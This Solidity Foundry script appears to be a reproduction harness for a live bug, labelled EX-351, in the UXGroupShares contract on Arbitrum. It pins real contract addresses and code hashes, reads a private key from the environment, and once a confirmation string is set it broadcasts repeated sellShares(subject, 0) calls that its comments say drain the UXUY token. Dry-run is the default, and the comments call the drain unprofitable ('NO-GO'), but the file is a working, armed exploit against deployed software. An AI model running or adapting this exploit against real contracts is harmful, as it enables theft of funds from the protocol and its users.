// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envOr(string calldata name, address defaultValue) external returns (address);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20View {
    function balanceOf(address) external view returns (uint256);
}

interface IUXGroupShares {
    function sharesSupply(address) external view returns (uint256);
    function sharesCapitals(address) external view returns (uint256);
    function sharesBalance(address, address) external view returns (uint256);
    function sellShares(address, uint256) external;
    function protocolFeePercent() external view returns (uint256);
    function subjectFeePercent() external view returns (uint256);
    function settlementTokenAddress() external view returns (address);
}

interface IUXUY is IERC20View {
    function isUsingWhitelist() external view returns (bool);
    function paused() external view returns (bool);
    function _whitelist(address) external view returns (bool);
}

/// @notice EX-351 (NO-GO) reproduction and preflight harness for UXGroupShares.sellShares(subject, 0).
/// Dry-run by default. Broadcasts NOTHING unless CONFIRM_BROADCAST is exactly
/// YES_I_UNDERSTAND_EX351_NO_GO AND PRIVATE_KEY is supplied in env. Never prints keys.
/// The bug is live and drains UXUY, but UXUY has no DEX/bridge exit and UXUY whitelist blocks
/// transfers to unwhitelisted pools; realizable USD value is $0. Do not broadcast for profit.
contract EX351SellShares {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant LOG = 0x000000000000000000636F6e736F6c652e6c6f67;

    address constant GROUP = 0x171Aeb58336aB8d51F0DA7d3fb97E1D886B85B4a;
    address constant UXUY = 0xE2035f04040A135c4dA2f96AcA742143c57c79F9;
    address constant DEFAULT_SUBJECT = 0xe94D1A17CD4Bf636aa3F22e03b40423bC586AF84;
    bytes32 constant CONFIRM = keccak256("YES_I_UNDERSTAND_EX351_NO_GO");

    function _log(string memory s) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string)", s));
        ok;
    }
    function _log(string memory s, uint256 v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,uint256)", s, v));
        ok;
    }
    function _log(string memory s, address v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,address)", s, v));
        ok;
    }
    function _log(string memory s, bool v) internal view {
        (bool ok, ) = LOG.staticcall(abi.encodeWithSignature("log(string,bool)", s, v));
        ok;
    }

    function run() external {
        require(block.chainid == 42161, "ABORT: wrong chain id (want Arbitrum 42161)");
        require(GROUP.code.length == 19247, "ABORT: UXGroupShares runtime size changed");
        require(
            keccak256(GROUP.code) == 0x06fb7ff4982185c500aad7d952183546fe99866e9c01b0f3eb70efd03d6e615c,
            "ABORT: UXGroupShares codehash changed"
        );
        require(UXUY.code.length == 18042, "ABORT: UXUY runtime size changed");
        require(
            keccak256(UXUY.code) == 0x5eaf8bd1d1eabd8d343bd3c04902ae3b21c857d7e78f835231a6e2886eb122d2,
            "ABORT: UXUY codehash changed"
        );
        require(IUXUY(UXUY).paused() == false, "ABORT: UXUY paused");
        require(IUXUY(UXUY).isUsingWhitelist(), "ABORT: whitelist unexpectedly disabled");
        require(IUXGroupShares(GROUP).protocolFeePercent() == 5, "ABORT: protocol fee changed");
        require(IUXGroupShares(GROUP).subjectFeePercent() == 15, "ABORT: subject fee changed");
        require(
            IUXGroupShares(GROUP).settlementTokenAddress() == UXUY,
            "ABORT: settlement token changed"
        );

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : address(0xA11CE);
        address subject = vm.envOr("SUBJECT", DEFAULT_SUBJECT);
        uint256 loops = vm.envOr("LOOPS", uint256(1));
        require(loops >= 1 && loops <= 10, "ABORT: LOOPS guard 1..10");

        uint256 supply = IUXGroupShares(GROUP).sharesSupply(subject);
        uint256 capital = IUXGroupShares(GROUP).sharesCapitals(subject);
        require(supply > 0, "ABORT: subject has no supply");
        require(capital > 0, "ABORT: subject has no capital");
        require(capital >= loops * 100e18, "ABORT: capital below 100e18 per call");
        require(IUXGroupShares(GROUP).sharesBalance(subject, sender) == 0, "ABORT: sender holds shares");

        _log("EX-351 NO-GO preflight OK. Subject:", subject);
        _log("Subject sharesSupply:", supply);
        _log("Subject sharesCapital (wei UXUY):", capital);
        _log("Sender is UXUY-whitelisted (usually false for fresh EOA):", IUXUY(UXUY)._whitelist(sender));
        _log("UXGroupShares UXUY balance (wei):", IUXUY(UXUY).balanceOf(GROUP));
        _log("DRY RUN - no broadcast unless CONFIRM_BROADCAST=YES_I_UNDERSTAND_EX351_NO_GO + PRIVATE_KEY.");
        _log("UXUY has no DEX/bridge exit; whitelist blocks transfers to unwhitelisted pools; realizable USD = $0. NO-GO.");

        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        bool armed = keccak256(bytes(confirm)) == CONFIRM && pk != 0;
        if (!armed) return;
        require(subject != sender, "ABORT: sender cannot be subject");

        vm.startBroadcast(pk);
        for (uint256 i = 0; i < loops; i++) {
            IUXGroupShares(GROUP).sellShares(subject, 0);
        }
        vm.stopBroadcast();
        _log("BROADCASTED NO-GO UXUY drain reproduction; calls:", loops);
    }
}
